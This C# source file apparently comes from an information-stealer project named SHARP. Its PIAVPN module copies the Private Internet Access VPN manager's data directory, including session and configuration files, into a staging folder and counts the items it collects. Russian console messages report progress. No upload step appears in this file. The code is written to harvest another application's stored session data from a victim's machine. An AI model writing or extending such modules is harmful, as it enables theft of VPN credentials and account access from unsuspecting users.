using System;
using System.IO;

namespace SHARP
{
    class PIAVPN
    {
        public static void SaveFileSession(string head)
        {
            string sourceDirectory = Help.CommonData + "\\pia_manager"; ;

            string targetDirectory = head + "\\VPN\\PIA (Private Internet Access) VPN";

            if (!Directory.Exists(sourceDirectory))
            {
                Console.WriteLine("Исходная директория не существует.");
                return;
            }

            if (!Directory.Exists(targetDirectory))
            {
                Directory.CreateDirectory(targetDirectory);
            }

            string[] files = Directory.GetFiles(sourceDirectory);

            foreach (string file in files)
            {
                string fileName = Path.GetFileName(file);
                string destFile = Path.Combine(targetDirectory, fileName);
                File.Copy(file, destFile, true);
                Console.WriteLine($"Файл {fileName} скопирован успешно.");
                Counting.pia++;

            }

            string[] subDirectories = Directory.GetDirectories(sourceDirectory);
            foreach (string subDirectory in subDirectories)
            {
                string subDirectoryName = Path.GetFileName(subDirectory);
                string targetSubDirectory = Path.Combine(targetDirectory, subDirectoryName);
                Directory.CreateDirectory(targetSubDirectory);
                Filemanager.CopyDirectory(subDirectory, targetSubDirectory);
                Counting.pia++;
            }

            Console.WriteLine("Копирование завершено.");
        }
    }
}


